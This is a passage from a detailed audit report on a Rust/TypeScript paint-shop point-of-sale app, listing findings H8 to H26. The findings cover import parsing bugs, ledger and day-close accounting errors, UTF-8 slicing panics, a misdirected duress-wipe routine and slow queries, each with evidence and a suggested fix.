let cost_paise = match get_field(row, &hmap, &["cost_price", "cost", "price", "unit_price"]) {
    Some(s) => parse_paise(&s).unwrap_or(item.cost_paise),
    None => item.cost_paise,
};
```

**Suggested fix**

Match on parse_paise's Option the way the items importer does: on None push an ImportRowError with the offending text, bump `skipped`, and `continue`. Keep the `item.cost_paise` default only for the genuinely-absent-column case.


### H8. An XLSX cell containing a line break is split into two CSV records on the way to the backend, creating a phantom item

- **Where:** `src/lib/spreadsheet.ts:43`
- **Dimension:** import

**Failure scenario**

> toCsvText correctly emits an embedded newline as a quoted multi-line field, but the Rust parser it feeds is line-oriented and quote-unaware across lines: parse_csv (src-tauri/src/commands/import.rs:83) does `raw.lines().collect()` before parse_csv_line ever sees a quote, so the record is torn in half. Import an .xlsx (the XLSX branch at spreadsheet.ts:21-35 preserves in-cell line breaks that the CSV branch would have lost) with headers `name,brand,label_line1` and a row `Asian Apcolite | Asian Paints | "Ultra White\n20L"`. The frontend sends `Asian Apcolite,Asian Paints,"Ultra White` + newline + `20L"`. The backend reads line 1 as fields ['Asian Apcolite','Asian Paints','Ultra White'] — label truncated — and line 2 as the single field ['20L'], which get_field maps to the `name` column (import.rs:268) because `name` is index 0. That is non-empty, so a brand-new item literally called "20L" is created with an auto-generated SKU (import.rs:453-456) and counted as `created`. The operator sees "8001 created" and has junk inventory rows that only surface when someone scans for them. Multi-line notes and addresses are routine in a customer's own spreadsheet, so this scales with the number of such cells.

**Evidence**

```
if (s.includes(",") || s.includes('"') || s.includes("\n")) {
      return `"${s.replace(/"/g, '""')}"`;
    }
```

**Suggested fix**

Either strip/replace newlines inside cells in toCsvText before quoting, or make the Rust parse_csv quote-aware across line boundaries (scan the raw string and only break a record on a newline seen outside quotes).


### H9. The `stock` cell does not strip thousands separators (unlike every other quantity) and a parse failure is silently ignored

- **Where:** `src-tauri/src/commands/import.rs:336`
- **Dimension:** import
- **Severity:** high *(raised as medium, corrected by impact review)*
- **Note:** only one verifier completed for this finding (a verifier agent crashed); confirmed by reproduction, not re-checked for impact.

**Failure scenario**

> The file's own parse_qty helper (import.rs:184-187) does `s.trim().replace(',', "").parse::<f64>()` precisely because spreadsheets write "1,250", and import_validation.rs:31 asserts `parse_qty("1,250") == Some(1250.0)`. This line bypasses that helper and calls the raw parse, so "1,000" yields Err, `.ok()` yields None, and the `if let (Some(item_id), Some(target_stock))` guard at line 507 is simply not entered — no stock movement, no ImportRowError, no increment of `skipped`. Import an 8000-row opening-stock sheet exported from Excel with thousands separators on the large SKUs: the run reports "8000 created, 0 skipped" and every item is created with the correct price and location but a stock balance of zero for exactly the high-volume items. Because the row is counted as `created`, nothing distinguishes it from a successful import, and re-running the file after fixing the formatting is safe only because the adjustment is delta-based — the operator has no way to know which rows silently lost their quantity. The dialog cannot warn either: `type: "number"` on src/domain/items/CsvImportDialog.tsx:20 is dead per the SpreadsheetImportDialog finding.

**Evidence**

```
let stock_qty = get_field(row, &hmap, &["stock", "qty", "quantity", "stock_qty", "current_stock", "inventory"])
    .and_then(|s| s.parse::<f64>().ok());
```

**Suggested fix**

Route this cell through the existing parse_qty-style cleanup (strip commas, then parse, then finite_qty) and push an ImportRowError when a non-empty stock cell fails to parse rather than dropping it.


### H10. The downloaded template ships an example row and a comment row that the backend imports as real data

- **Where:** `src/lib/spreadsheet.ts:96`
- **Dimension:** import
- **Severity:** high *(raised as medium, corrected by impact review)*
- **Note:** only one verifier completed for this finding (a verifier agent crashed); confirmed by reproduction, not re-checked for impact.

**Failure scenario**

> downloadTemplate writes three lines: the header, a fully-populated example row ("Asian Paints Apex, AP-APEX-20L, 8901234567890, Asian Paints, Exterior, ..." from src/domain/items/CsvImportDialog.tsx:6-20), and the note line. The Rust parse_csv has no comment convention — import.rs:95-105 only skips lines that are blank or whose fields are all empty — so both extra lines arrive as data rows. The note line parses to a single field, get_field maps it to the `name` column (import.rs:268), it is non-empty, so to_title_case turns it into an item literally named "# * = Required Column" with an auto-generated SKU and ₹0 prices. The example row creates a real "Asian Paints Apex" item at ₹1500 retail / ₹1200 cost with barcode 8901234567890 and stock 25 — a fabricated stock movement against a SKU the shop does not own. The user's workflow is exactly the one the dialog advertises ("Need a template?" → download → fill in → upload), and the note sits below the data so it survives a paste-in-rows edit. The xlsx branch at line 104 has the same three-row payload. Nothing in the preview flags either row, since preview validation is inert.

**Evidence**

```
const REQUIRED_NOTE = "# * = required column";
...
  if (format === "csv") {
    downloadBlob(
      new Blob([header.join(",") + "\n" + example.join(",") + "\n" + REQUIRED_NOTE + "\n"], {
```

**Suggested fix**

Drop REQUIRED_NOTE from the generated file (the required marker is already the `*` in the header) and either omit the example row or make the backend skip a leading `#` line.


### H11. Backup file picker accepts any path but the restore path validator only allows the app's own LOCALAPPDATA backups folder — a backup carried on USB/Desktop can never be restored

- **Where:** `src-tauri/src/commands/backup.rs:26`
- **Dimension:** ipc
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> The shop's SSD fails. The owner reinstalls on a new PC, launches the app, and takes the "Recover from backup file" branch. `firstLaunchRestore.tsx` calls `ipc.pickBackupFile()`, the native dialog opens unrestricted, and the owner selects `E:\shop-backup-2026-09-14.pkb1` from the USB stick that holds the only off-machine copy. `restore_into_first_launch` then calls `canonicalize_and_validate_path`, whose allowlist is exactly three directories: `%LOCALAPPDATA%\paintkiduakan\backups` (returned twice by `list_backup_targets`), the app_data_dir, and the OS temp dir. `E:\...` matches none, so the command returns `"path not in allowed backup directory: E:\shop-backup-2026-09-14.pkb1"`. The one allowed directory was created empty by `list_backup_targets`'s own `create_dir_all` seconds earlier on this fresh install, so there is nothing in it to pick. Identical failure for a backup on the Desktop, in Downloads, or in a synced OneDrive folder — i.e. every location a backup actually survives a machine loss in. The Browse button and the validator are in direct contradiction, and the validator wins.

**Evidence**

```
// src-tauri/src/commands/backup.rs:26-71
fn canonicalize_and_validate_path<R: tauri::Runtime>(raw: &str, app: &tauri::AppHandle<R>) -> Result<PathBuf, String> {
    ...
    let targets = crate::backup::list_backup_targets()
        .map_err(|e| format!("cannot resolve backup targets: {e}"))?;
    let mut allowed_dirs: Vec<PathBuf> = targets
        .iter()
        .map(|t| PathBuf::from(&t.path))
        .chain(std::iter::once(live_db_dir))
        .chain(std::iter::once(std::env::temp_dir()))
        .collect();
    ...
    if !is_allowed {
        return Err(format!("path not in allowed backup directory: {}", canonical.display()));
```

**Suggested fix**

Treat a path the owner selected through `cmd_pick_backup_file` as in-scope: have that command return a one-shot token (or push the canonicalized pick onto a short-lived allowlist in AppState) that `restore`/`test_restore`/`restore_into_first_launch` accept alongside the backup-target dirs. The magic-byte + AEAD checks already gate what the file can do, so the directory allowlist is not what makes restore safe.


### H12. Customer ledger debits the full sale total and never credits counter payments, so the statement balance disagrees with the outstanding shown on the same customer record

- **Where:** `src-tauri/src/commands/customer_ledger.rs:85`
- **Dimension:** money
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> Column 4 — `COALESCE(total - paid_amount, 0)` — is selected and then never read; `r.get(3)` is `total`. The ledger's only other source is `customer_payments`; `sale_payments` (money taken at the counter) is never joined, so a counter payment produces neither a smaller debit nor a credit row. Customer Ramesh, opening_balance_paise = 0, one final bill INV/0001 for 10,000,000 paise (₹1,00,000) paid in full in cash at the counter. `customer_outstanding_impl` (customer_ledger.rs:158, `opening + SUM(total - paid_amount) - SUM(customer_payments)`) returns 0, and `src/domain/customers/CustomerDetail.tsx:94` renders "Outstanding ₹0.00". The Ledger tab on the same customer calls `customer_ledger` and `src/domain/customers/CustomerLedgerView.tsx:54` renders "Closing ₹1,00,000.00" from `closing_balance_paise`. The printed/《shown》statement of account claims the customer owes the entire bill he already paid. Every counter payment ever taken inflates the ledger closing balance by exactly that amount.

**Evidence**

```
        let mut stmt = c.prepare(
            "SELECT id, no, created_at, total, COALESCE(total - paid_amount, 0)
             FROM sales
             WHERE customer_id = ?1 AND status = 'final'
             ORDER BY created_at ASC, id ASC",
        )?;
        let sale_rows = stmt.query_map(params![customer_id], |r| {
            ...
                debit_paise: r.get::<_, i64>(3)?,
                credit_paise: 0,
```

**Suggested fix**

Read column 4 instead of column 3 (`debit_paise: r.get::<_, i64>(4)?`) so a sale debits only its unpaid remainder, matching `customer_outstanding_impl`. (The alternative — keeping debit = total and adding a credit row per `sale_payments` row — also reconciles, but changes the row set the UI renders.) The existing test `ledger_running_balance_computed_oldest_first` passes only because every fixture sale has `paid_amount = 0`; add a case with a partly-paid sale asserting `closing_balance_paise == customer_outstanding_impl(...).outstanding`.


### H13. Returns refund at the item master's current retail price, not the price on the bill — silently short-refunding the customer after any price change

- **Where:** `src/pos/sales/ReturnPage.tsx:213`
- **Dimension:** money
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> `item` here is an `ItemSearchHit` (the item master row), so `price` is the item's CURRENT retail price. `findSourceSaleItem` (src/pos/sales/refundable.ts:18-30) returns only `sale_item_id`, `sale_id` and `refundable_qty` — it never carries back the price actually charged, and `ReturnCartLine` (src/pos/types.ts:97-107) has no field for it. Under-refund: 1 L Asian Royale sold 10 Aug at its then-retail 50000 paise (₹500); on 1 Sep the shop drops retail to 40000; customer returns it on 5 Sep. The line prefills 40000, the backend guard `l.refund_paise > price` (return_sale.rs:221) sees 40000 > 50000 = false and accepts, and the customer is handed back ₹400 for an item he paid ₹500 for, with nothing on screen flagging the gap. Blocked-return direction: the same item sold at a negotiated 45000 while master retail is 50000 — the backend rejects with "line 0: refund 50000 per unit exceeds the price charged on the bill (45000)" and the cashier cannot complete a legitimate return until she manually retypes the price.

**Evidence**

```
      return [
        ...prev,
        {
          sale_item_id: source?.sale_item_id ?? 0,
          item_id: item.id,
          item_name: formatHitName(item),
          qty: 1,
          price: item.retail_price_paise,
          unit_code: item.unit_code,
          sale_id: source?.sale_id ?? null,
// ...line 317:
        refund_paise: Math.round(line.price),
```

**Suggested fix**

Add `price` (and `line_discount`) to `SourceSaleItemMatch` in src/pos/sales/refundable.ts — `sale.items` already carries `price` and `line_discount` from `load_items` — and in `addLineFromItem` use `source?.price ?? item.retail_price_paise`, falling back to master retail only when the item is genuinely not on the linked bill.


### H14. Day-close cash total ignores customer credit settlements, producing a phantom surplus on every day a credit customer pays in cash

- **Where:** `src-tauri/src/commands/day_close.rs:216`
- **Dimension:** money

**Failure scenario**

> `cash_sales_impl` is the only source of `cash_sales_paise`, and it reads exactly two tables: `sale_payments` (above) and `sale_return_payments` (line 242). `grep -n customer_payments src-tauri/src/commands/day_close.rs` returns nothing. But `record_customer_payment_impl` (customer_ledger.rs:247) inserts a `customer_payments` row with an operator-chosen mode, and a credit customer settling arrears at the counter hands over physical cash that goes into the same drawer. Day 2026-09-21: sales of ₹8,000 cash, plus one credit customer settling ₹20,000 in cash. `closing_cash = opening + 8,000 + cash_in - cash_out`; the operator counts the drawer and finds ₹28,000 more than the opening float, so `variance_paise = actual - closing = +20,000` is written into `day_close` as an unexplained surplus. This repeats every day arrears are collected, and a real ₹20,000 shortage on such a day nets to zero variance — the control that day-close exists to provide is inert.

**Evidence**

```
        let mut stmt = c.prepare(
            "SELECT sp.mode, sp.amount_paise
             FROM sale_payments sp
             JOIN sales s ON s.id = sp.sale_id
             WHERE (?1 IS NULL OR s.user_id = ?1)
               AND s.date = ?2
               AND s.status = 'final'",
        )?;
```

**Suggested fix**

Add a third query in `cash_sales_impl` summing `customer_payments.amount_paise WHERE mode = 'cash' AND created_at` falls on `date` (it is stored as `date_to_ms(req.date)`, so compare against the day's ms window, not the `day` string), and `saturating_add` it into `cash`. Subtract cash `vendor_payments` the same way if vendors are paid from the drawer.


### H15. A return silently restates an already-closed day's sales report, and the report's payment-mode breakdown no longer sums to its own grand total

- **Where:** `src-tauri/src/commands/reports.rs:60`
- **Dimension:** money

**Failure scenario**

> `create_sale_return` mutates the original sale in place — `UPDATE sales SET total = MAX(0, total - ?1), paid_amount = MAX(0, paid_amount - ?2)` (return_sale.rs:405-410) — but writes nothing to `sale_payments`, and `sale_returns` rows carry their own `date` and never appear in `daily_sales`. 1 Sep: a single bill, ₹1,000, all cash; the day is closed with zero variance and the owner records ₹1,000 of sales. 6 Sep: a ₹300 cash return against that bill. Re-open Daily Sales for 1 Sep: `grand_total` is now ₹700 while `by_mode` still reads `cash: ₹1,000`. The two halves of the same report contradict each other by the refund amount, 1 Sep's revenue figure has changed after the day was locked, and nothing in the 1 Sep report names the return that caused it. An auditor reconciling the closed day-close row (cash_sales ₹1,000) against the report (₹700) has no way to explain the gap from the report alone.

**Evidence**

```
            "SELECT s.date AS day,
                    COUNT(*) AS bills,
                    SUM(total) AS grand_total,
                    SUM(bill_discount) AS total_discount
             FROM sales s
             WHERE status = 'final' AND s.date BETWEEN ?1 AND ?2
// ...line 81:
            "SELECT s.date AS day, sp.mode, sp.amount_paise
             FROM sales s
             JOIN sale_payments sp ON sp.sale_id = s.id
             WHERE s.status = 'final' AND s.date BETWEEN ?1 AND ?2",
```

**Suggested fix**

Stop rewriting the historical sale: record the refund as its own dated row and derive the net. Minimally, make `daily_sales` self-consistent by joining `sale_returns`/`sale_return_payments` on `sr.date` and returning refunds as their own per-day and per-mode figures, so `grand_total` and `by_mode` are both stated net (or both gross) of returns.


### H16. `opening_cash == 0` is treated as "not supplied" and silently replaced by yesterday's carry-forward, fabricating a shortage for any shop that banks its drawer nightly

- **Where:** `src-tauri/src/commands/day_close.rs:432`
- **Dimension:** money

**Failure scenario**

> `NewDayClose.opening_cash` is a plain `i64`, so a deliberately-entered zero is indistinguishable from an omitted value. Shop deposits the whole drawer at the bank each evening and starts every morning at ₹0. Yesterday's close recorded `actual_cash_paise = 4,750,000` (₹47,500) before the deposit. Today the operator correctly enters opening ₹0, the day takes ₹12,000 cash, and she counts ₹12,000. `opening` is silently overwritten with 4,750,000, `closing_cash = 4,750,000 + 1,200,000 = 5,950,000`, and `variance_paise = 1,200,000 - 5,950,000 = -4,750,000` — a ₹47,500 shortage recorded against that cashier, permanently, on a day nothing went missing. `trigger_day_close_shop` (line ~525) has the identical sentinel via `last_opening_shop`.

**Evidence**

```
    let day = req.date.unwrap_or_else(today);
    // Resolve opening_cash default = last carry-forward.
    let opening = if req.opening_cash == 0 {
        last_opening_for(db, user_id, &day)?
    } else {
        req.opening_cash
    };
```

**Suggested fix**

Make the field `Option<i64>` (`opening_cash: Option<i64>`) and branch on `None` rather than on `0`, in both `trigger_day_close` and `trigger_day_close_shop`; the frontend already has to decide whether it is defaulting or submitting a real figure.


### H17. Purchase line qty is checked for NaN but not for infinity or overflow, so one typed number can saturate a vendor's outstanding to i64::MAX and poison stock balances

- **Where:** `src-tauri/src/commands/purchases.rs:344`
- **Dimension:** money
- **Severity:** high *(raised as medium, corrected by impact review)*
- **Note:** only one verifier completed for this finding (a verifier agent crashed); confirmed by reproduction, not re-checked for impact.

**Failure scenario**

> Every sale path guards with `!l.qty.is_finite()` (final_sale.rs:24, fbill.rs:22, edit.rs:28, return_sale.rs:141); this one checks only `is_nan()`. The Inward quantity field is `<input type="number" min={0}` with no `max` (src/pos/purchases/InwardPage.tsx:560-566) and `onChange={(e) => setEntryQty(Number(e.target.value))}`, so `1e308` is accepted verbatim. `purchase_total` (purchases.rs:137-141) then evaluates `(1e308 * 10000.0).round() as i64`, which in Rust saturates rather than wrapping, giving `purchases.total_paise = 9223372036854775807`. `vendor_outstanding_impl` (vendor_ledger.rs:41) immediately computes `opening_balance + total_purchases - total_payments` on unchecked i64 — that addition overflows and panics in a debug build; in release it wraps to a large negative outstanding. `outstanding_report` (reports.rs:296-301) sums the same column. The same line also writes `stock_movements.qty = 1e308`, which the balance triggers propagate into `stock_balances`, permanently corrupting that item's on-hand figure.

**Evidence**

```
    for (i, l) in req.lines.iter().enumerate() {
        if l.qty <= 0.0 || l.qty.is_nan() {
            return Err(PurchaseError::BadQty(i));
        }
```

**Suggested fix**

Change the guard to `if !l.qty.is_finite() || l.qty <= 0.0` to match every sale path, and add an upper bound on the line value (the frontend money parser already caps at 100_000_000_000 paise in src/lib/money.ts:25; apply the same ceiling to `purchase_total`) so a saturating cast can never reach the DB.


### H18. make_name_abbreviation byte-slices a UTF-8 string at index 3, panicking inside the DB lock and poisoning it for the process lifetime

- **Where:** `src-tauri/src/commands/items.rs:213`
- **Dimension:** panics
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> `clean.len()` is BYTES, `clean[..take]` slices by bytes. Any name whose first alphabetic run begins with two 2-byte chars, or one 4-byte char, puts byte index 3 inside a char. I compiled and ran the exact function: "Ярко" -> panic `end byte index 3 is not a char boundary; it is inside 'р'`; "αβγ" -> panic; "üü" -> panic; "𝐀𝐬ian Paints" (Unicode-bold text, routinely pasted from WhatsApp/Instagram product lists) -> panic. Two reachable callers, both holding the DB connection mutex: (a) `brands.rs:207` inside `db.with_raw(...)` in `preview_next_barcode`, which the item form calls live as the user types the name — so typing "üü" into the name box is enough; (b) `items.rs:192` in `mint_next_sku`, called at `items.rs:363` inside `db.with_tx(...)` in `create_item`. The panic unwinds through the `MutexGuard` taken at `db/mod.rs:1763`/`1751`, so `std::sync::Mutex` marks BOTH `Db::conn` and `AppState.db` poisoned. Nothing in the codebase ever calls `clear_poison`/`into_inner` on either, so from that keystroke onward every one of the 26 `state.db.lock()` sites returns `Err` forever and every DB-backed command answers "An unexpected error occurred" until the app is restarted — an in-progress cart included.

**Evidence**

```
        if abbr.is_empty() {
            // First word: take up to 3 chars
            let take = clean.len().min(3);
            abbr.push_str(&clean[..take].to_uppercase());
```

**Suggested fix**

Slice by chars, not bytes: `abbr.extend(clean.chars().take(3).flat_map(char::to_uppercase))`. Same for the `clean.len() < 2` check, which is also a byte count.


### H19. parse_paise slices the fractional part at byte index 2 — a non-ASCII character in any price cell panics the whole CSV import transaction

- **Where:** `src-tauri/src/commands/import.rs:156`
- **Dimension:** panics
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> `frac_part.len() > 2` is a byte length, so the guard passes while byte index 2 sits inside a multi-byte char. Compiled and ran the exact function: `parse_paise("100.5–200")` (en-dash price range, ordinary in supplier price lists) panics `end byte index 2 is not a char boundary; it is inside '–'`; `"250.5°"` and `"12.9€5"` panic the same way. `cmd_import_items_csv` opens `db.with_tx(|tx| { ... })` at import.rs:263 and calls `parse_paise` at lines 293, 304 and 315 INSIDE that closure, so the panic unwinds while the `Db::conn` guard from `db/mod.rs:1763` is held. Result: the owner imports one supplier CSV with one odd price cell, the import neither succeeds nor reports a row error, and the `Db::conn` + `AppState.db` mutexes are poisoned — the app's entire database surface is dead until restart. Note the surrounding code already worried about this class of bug ("Checked: `overflow-checks = false` in the release profile") and still missed the slice.

**Evidence**

```
    if let Some(dot_pos) = cleaned.find('.') {
        let int_part = &cleaned[..dot_pos];
        let mut frac_part = &cleaned[dot_pos + 1..];
        if frac_part.len() > 2 {
            frac_part = &frac_part[..2];
        }
```

**Suggested fix**

`frac_part = &frac_part[..frac_part.char_indices().nth(2).map_or(frac_part.len(), |(i,_)| i)]`, or simply take chars: `frac_part.chars().take(2).collect::<String>()`. Either way the `rupees`/`paise` parses then fail cleanly and the row is reported via `ImportRowError` as intended.


### H20. A single panic anywhere inside a DB closure permanently bricks the app: Db::conn is expect()'d and no poison is ever cleared, although the codebase uses into_inner() elsewhere

- **Where:** `src-tauri/src/db/mod.rs:1763`
- **Dimension:** panics
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> Five accessors — `with_conn` (1695), `with_conn_immediate` (1723), `with_raw` (1751), `with_tx` (1763), `backup_to` (1795) — take `self.conn.lock().expect("db lock poisoned")`, and the closure they hand `&Connection` to is arbitrary command code. `panic = "unwind"` (Cargo.toml:170), so any panic in that closure (see the two findings above) drops the guard during unwind and poisons the mutex rather than killing the process. From then on `Mutex::lock()` returns `Err` forever: the 26 command-level `state.db.lock().map_err(|_| AppError::Internal("lock poisoned".into()))` sites turn every sale, every stock movement and every report into a generic toast, and any code path that reaches `Db`'s own accessors panics again on the `expect`. The recovery idiom is already in this repo — `commands/settings.rs:394` and `commands/auth/types.rs:93` both use `.lock().unwrap_or_else(|e| e.into_inner())` — it was simply never applied to the two mutexes that matter most. The cashier's only remedy is killing and relaunching the app, losing the in-flight cart.

**Evidence**

```
    pub fn with_tx<F, R, E>(&self, f: F) -> Result<R, E>
    where
        F: FnOnce(&Connection) -> Result<R, E>,
        E: From<rusqlite::Error>,
    {
        let conn = self.conn.lock().expect("db lock poisoned");
```

**Suggested fix**

Use `self.conn.lock().unwrap_or_else(|e| e.into_inner())` in all five `db/mod.rs` accessors and at the `state.db.lock()` call sites (a poisoned `Connection` is not logically corrupt here — the transaction either committed or rolled back), so one bad row can no longer take the whole shop offline.


### H21. Second char-boundary panic in the same helper: the short-abbreviation fallback slices &clean[..1]

- **Where:** `src-tauri/src/commands/items.rs:229`
- **Dimension:** panics
- **Severity:** high *(raised as medium, corrected by impact review)*
- **Note:** only one verifier completed for this finding (a verifier agent crashed); confirmed by reproduction, not re-checked for impact.

**Failure scenario**

> `&clean[..1]` panics whenever `clean` starts with any multi-byte char. It is reached when `abbr.len()` (again bytes) is under 2 after the main loop, which happens when uppercasing shrinks the string: an item named "ı" (U+0131, Turkish dotless i, 2 bytes, alphabetic) produces `abbr = "I"` (1 byte) from the first branch, falls into this block with `clean = "ı"`, and panics on `&clean[..1]`. Same blast radius as the line-213 site — it runs inside `db.with_raw`/`db.with_tx` — so it poisons the DB mutexes too. Reported separately because fixing line 213 alone leaves this one live.

**Evidence**

```
    if abbr.len() < 2 {
        if let Some(first_word) = words.first() {
            let clean: String = first_word.chars().filter(|c| c.is_alphabetic()).collect();
            while abbr.len() < 2 && !clean.is_empty() {
                abbr.push_str(&clean[..1].to_uppercase());
```

**Suggested fix**

`if let Some(c) = clean.chars().next() { while abbr.chars().count() < 2 { abbr.extend(c.to_uppercase()); } }` — and count chars, not bytes, in the `< 2` test.


### H22. Duress wipe opens the wrong file: the real keywrap row survives and the real DB path is overwritten with an empty sealed keystore

- **Where:** `src-tauri/src/security/pin_entry.rs:170`
- **Dimension:** pde
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> Owner enters the duress PIN. The wipe thread secure_deletes <app_dir>/<hash>.db plus its -wal/-shm (anti_forensic.rs:66-71 renames then unlinks, so the path no longer exists). It then calls open_keystore(<hash>.db). Because that path no longer exists, open_keystore skips its decrypt branch (keystore.rs:126-135), creates a fresh empty SQLite temp file, applies KEYSTORE_SCHEMA and returns Ok. delete_by_role(Real) therefore runs against an empty table — a no-op — and conn.close() seals that empty keystore and writes it to original_path, i.e. back onto the real DB path. Net result: (a) the genuine keystore at <hash>.keystore is never touched, so the id=1 role='real' keywrap row survives the duress event intact; (b) a DPAPI blob now sits at the real DB path. Two consequences. Deniability: the model recorded in commit 94d7b8c and in the comment above KEYSTORE_SCHEMA — "two [rows] with id 1 missing after a duress wipe" — is false; an examiner who opens the sidecar after a duress wipe still finds three rows, one explicitly labelled 'real', which proves a real database existed and that the shop shown is a decoy. Recovery: the legitimate owner afterwards runs restore_from_recovery, which succeeds at unwrapping the DEK from the surviving real row and then calls db::Db::open(&db_path, &dek) — that path now holds the sealed blob, so is_fresh_database (db/mod.rs:1297-1304) fails with SQLITE_NOTADB and recovery is impossible even from a legitimate external copy.

**Evidence**

```
// pin_entry.rs:140-173 — `ks` is the *database* path, not the keystore path
pub(crate) fn spawn_duress_wipe(
    real_db_path: &Path,
    keystore_db_path: &Path,
...
    let ks = keystore_db_path.to_path_buf();
...
            for ext in ["", "-wal", "-shm"] { ... secure_delete(&p); }

            if let Ok(conn) = crate::commands::auth::open_keystore(&ks) {
                let _ = keywrap::delete_by_role(&conn, PinRole::Real);
                let _ = conn.close();
            }

```

**Suggested fix**

Pass the keystore path, not the DB path: at pin_entry.rs:56-61 and lockout.rs:372-377 pass crate::commands::auth::keystore_path(db_path) (try_unlock already computes exactly this at pin_entry.rs:33). Rename the parameter to `keystore_path` so the type-less String path cannot be confused again, and make the wipe thread treat a failed open_keystore as an error worth logging rather than silently skipping the row deletion.


### H23. Low-stock filter on the items list runs a correlated subquery that rescans all of stock_balances per item — 87s measured at 20k items, holding the global DB mutex

- **Where:** `src-tauri/src/commands/items.rs:673`
- **Dimension:** perf
- **Severity:** high *(raised as critical, corrected by impact review)*
- **Corroborated:** DUP-LOWSTOCK — sql + perf measured the same query

**Failure scenario**

> Reference to `i.min_stock` (outer table) inside the subquery makes it correlated, so SQLite re-executes the entire `stock_balances` GROUP BY once per candidate item. `paged_query` (src-tauri/src/db/list.rs:113-131) runs it TWICE — once for rows, once for `COUNT(*)` with no LIMIT. I built the exact schema + indexes from schema_final.sql with 20k items / 20k stock_balances rows and measured it: plan is `SEARCH i USING INDEX idx_items_is_active_name (is_active=?)` + `CORRELATED LIST SUBQUERY 1 -> SCAN stock_balances USING COVERING INDEX idx_stock_balances_item_qty`; the COUNT took **87.5 seconds**. The self-contained variant in `list_items` (items.rs:582-584, which uses `(SELECT min_stock FROM items i2 WHERE i2.id = item_id)` so it materializes once) returned the identical 2400 rows in **0.042 seconds** — a 2000x difference on the same data. Concrete path: cashier opens Items, ticks the "Low stock" checkbox (`low_stock_only: lowStockOnly` in the serverSource filters, src/domain/items/ItemList.tsx:119). `cmd_list_items_paged` holds `state.db.lock()` for the whole call, so every other IPC command — scanning a barcode at the POS, saving a sale — blocks behind it. On cheap Windows hardware with SQLCipher decrypting every page read, this is minutes of a fully frozen app, not 87 seconds.

**Evidence**

```
        if low_stock_only {
            wheres.push(
                "i.id IN (SELECT item_id FROM stock_balances GROUP BY item_id HAVING SUM(qty) <= i.min_stock)"
            );
```

**Suggested fix**

Use the same self-contained form `list_items` already uses: `i.id IN (SELECT item_id FROM stock_balances GROUP BY item_id HAVING SUM(qty) <= (SELECT min_stock FROM items i2 WHERE i2.id = item_id))`. That decorrelates it, so SQLite materializes the low-stock set once.


### H24. ReportsPage caps sale detail at 2000 rows and then aggregates in JS, so brand / customer-type / payment breakdowns silently report a fraction of the selected range

- **Where:** `src/pos/salesReport/ReportsPage.tsx:251`
- **Dimension:** perf

**Failure scenario**

> `cmd_list_sales` does not clamp the limit (src-tauri/src/commands/sales/final_sale.rs:328 `limit.unwrap_or(100)`), and `list()` ends with `ORDER BY s.date DESC, s.id DESC LIMIT ?` (final_sale.rs:239). At ~200k sales over 5 years (~40k/yr), an owner setting from=2025-01-01 to=2025-12-31 gets only the newest 2000 sales — roughly the last 18 days. `salesByBrand`, `salesByCustomerType` and `paymentModeTotals` are all `useMemo`s over that truncated `salesDetail` array, while the sales table directly above them is built from `dailySales(from,to)`, which IS complete (SQL GROUP BY, no cap). The page therefore renders a correct grand total for the year next to a brand breakdown summing to ~5% of it, with no truncation indicator anywhere. The owner reads it as "Asian Paints did ₹1.2L this year". Worse, `list()` is N+1: `for r in rows { s.items = load_items(c, s.id)?; }` (final_sale.rs:245-249) fires one extra query per sale, so 2001 SQLCipher queries run on the locked DB mutex every time the owner changes a date.

**Evidence**

```
    Promise.all([
      dailySales(from, to),
      listSales(from, to, 2000),
    ])
```

**Suggested fix**

Aggregate in SQL. Add report commands that do `SELECT brand, SUM(...) FROM sale_items JOIN ... WHERE s.date BETWEEN ?1 AND ?2 GROUP BY brand` (and the same for customer type and payment mode) and drop the `listSales(from,to,2000)` hydration entirely — nothing on this page needs individual sale rows.


### H25. Thermal receipt printing can never succeed: `created_at` is sent as a date string to an `i64` field

- **Where:** `src/pos/sales/printReceipt.ts:65`
- **Dimension:** print
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> Windows counter, owner has configured an 80 mm thermal receipt printer (`receiptPaperSize = "thermal-80mm"`). Cashier saves a bill and `printSaleReceipt` takes the thermal branch at printReceipt.ts:127-134, calling `cmd_print_receipt` with `receipt_data.created_at = "2026-09-21"` (Sale.date is an ISO `YYYY-MM-DD` string). Tauri deserializes command arguments into `ReceiptData` BEFORE the command body runs, so serde fails with `invalid type: string "2026-09-21", expected i64`. `ipc_auth::authorize`, `validate_printer_name` and `build_receipt` never execute. SalesPage's `tryPrintReceipt` catches it and shows `toast.warning("Receipt not printed: …")`; nothing is ever sent to the printer. The identical bug is at printReceipt.ts:222 (`created_at: ret.date`) for return receipts, so return slips never print either. There is no frontend test for `buildReceiptData` (tests/frontend/ has no printReceipt test), which is why this survived.

**Evidence**

```
// src/pos/sales/printReceipt.ts:64-65
    sale_number: sale.no ?? "—",
    created_at: sale.date ?? "",

// src-tauri/src/commands/printing.rs:49-50
    pub sale_number: String,
    pub created_at: i64,

// src-tauri/src/commands/sales/helpers.rs:20 (the Sale struct behind the TS `Sale` type)
    pub date: String,
```

**Suggested fix**

Send milliseconds, which is what `format_ms_date` at printing.rs:135-142 expects: `created_at: sale.created_at` (the numeric epoch-ms field on Sale) or `Date.parse(sale.date)`. Add a vitest that asserts `typeof buildReceiptData(sale, settings).created_at === "number"` so the wire contract is pinned.


### H26. Inward save has no in-flight guard — a double-press creates two purchases, doubling stock and vendor payable

- **Where:** `src/pos/purchases/InwardPage.tsx:173`
- **Dimension:** react
- **Severity:** high *(raised as critical, corrected by impact review)*
- **Corroborated:** DUP-INWARD — ux + react found the same double-submit

**Failure scenario**

